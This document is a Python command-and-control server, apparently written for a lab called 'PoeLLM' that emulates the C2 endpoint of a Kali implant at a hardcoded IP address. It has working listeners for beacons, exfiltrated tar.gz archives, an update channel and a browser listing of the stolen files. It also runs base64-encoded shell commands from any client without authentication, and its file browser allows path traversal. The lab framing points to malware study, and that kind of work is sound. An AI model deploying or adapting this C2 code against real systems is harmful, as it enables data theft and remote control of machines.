#!/usr/bin/env python3
"""Host-side C2 for the PoeLLM lab (runs on the Windows box, bridged LAN).

Answers at the planted C2 address (92.119.165.74) once that IP is assigned to
the Ethernet adapter, so a Kali implant that *resolves* that address talks to
this machine instead of its own loopback.

Ports (raw TCP, matching the implant):
  3778  beacon  - logs the fixed-size JSON poll
  5001  shell   - base64 line protocol; runs the command, returns base64 output
  5002  update  - logs the update poll
  9999  exfil   - 8-byte big-endian length + tar.gz; saved to ./received/exfil-<ts>.tgz
  81    http    - serves the update payload (for the implant's --update)
  8080  http    - browse/download what was received, from any browser

Run:  python c2_host.py
"""
import base64
import socketserver
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HERE = Path(__file__).resolve().parent
RECV = HERE / "received"
RECV.mkdir(exist_ok=True)
LOG = HERE / "c2.log"


def log(msg):
    line = f"{time.strftime('%Y-%m-%dT%H:%M:%S')} {msg}"
    print(line, flush=True)
    with LOG.open("a", encoding="utf-8") as f:
        f.write(line + "\n")


class Beacon(socketserver.StreamRequestHandler):
    def handle(self):
        for raw in self.rfile:
            log(f"[beacon] {self.client_address[0]}: {raw.decode('utf-8', 'replace').strip()}")


class Shell(socketserver.StreamRequestHandler):
    def handle(self):
        log(f"[shell] connect from {self.client_address[0]}")
        for raw in self.rfile:
            cmd = base64.b64decode(raw.strip()).decode("utf-8", "replace")
            log(f"[shell] $ {cmd}   ({self.client_address[0]})")
            try:
                r = subprocess.run(cmd, shell=True, capture_output=True, timeout=20)
                out = r.stdout + r.stderr
            except subprocess.TimeoutExpired:
                out = b"timeout\n"
            self.wfile.write(base64.b64encode(out) + b"\n")
            self.wfile.flush()


class Update(socketserver.StreamRequestHandler):
    def handle(self):
        for raw in self.rfile:
            log(f"[update] {self.client_address[0]}: {raw.decode('utf-8', 'replace').strip()}")


class Exfil(socketserver.StreamRequestHandler):
    def handle(self):
        n = int.from_bytes(self.rfile.read(8), "big")
        data = bytearray()
        while len(data) < n:
            chunk = self.rfile.read(n - len(data))
            if not chunk:
                break
            data += chunk
        f = RECV / f"exfil-{int(time.time())}.tgz"
        f.write_bytes(bytes(data))
        log(f"[exfil] {self.client_address[0]} -> {f.name} ({n} bytes)")


class _TCP(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def serve_tcp(port, handler):
    _TCP(("0.0.0.0", port), handler).serve_forever()


class UpdateHTTP(BaseHTTPRequestHandler):
    def do_GET(self):
        log(f"[http:81] {self.client_address[0]} GET {self.path}")
        body = b"# PoeLLM lab - update channel\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class Browse(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/files/"):
            p = RECV / self.path[len("/files/"):]
            if p.is_file():
                data = p.read_bytes()
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                return
            self.send_error(404)
            return
        files = sorted(RECV.glob("*"), key=lambda p: p.stat().st_mtime, reverse=True)
        rows = "".join(
            f'<li><a href="/files/{p.name}">{p.name}</a> &mdash; {p.stat().st_size} B</li>'
            for p in files
        ) or "<li>(nothing received yet)</li>"
        body = (
            f"<html><body><h3>PoeLLM C2 &mdash; received files</h3><ul>{rows}</ul></body></html>"
        ).encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


def main():
    log(f"[c2] host C2 starting; received -> {RECV}")
    for p, h in ((3778, Beacon), (5001, Shell), (5002, Update), (9999, Exfil)):
        threading.Thread(target=serve_tcp, args=(p, h), daemon=True).start()
    threading.Thread(
        target=lambda: ThreadingHTTPServer(("0.0.0.0", 81), UpdateHTTP).serve_forever(),
        daemon=True,
    ).start()
    threading.Thread(
        target=lambda: ThreadingHTTPServer(("0.0.0.0", 8080), Browse).serve_forever(),
        daemon=True,
    ).start()
    log("[c2] listening 81(http) 3778(beacon) 5001(shell) 5002(update) 8080(browse) 9999(exfil)")
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    main()
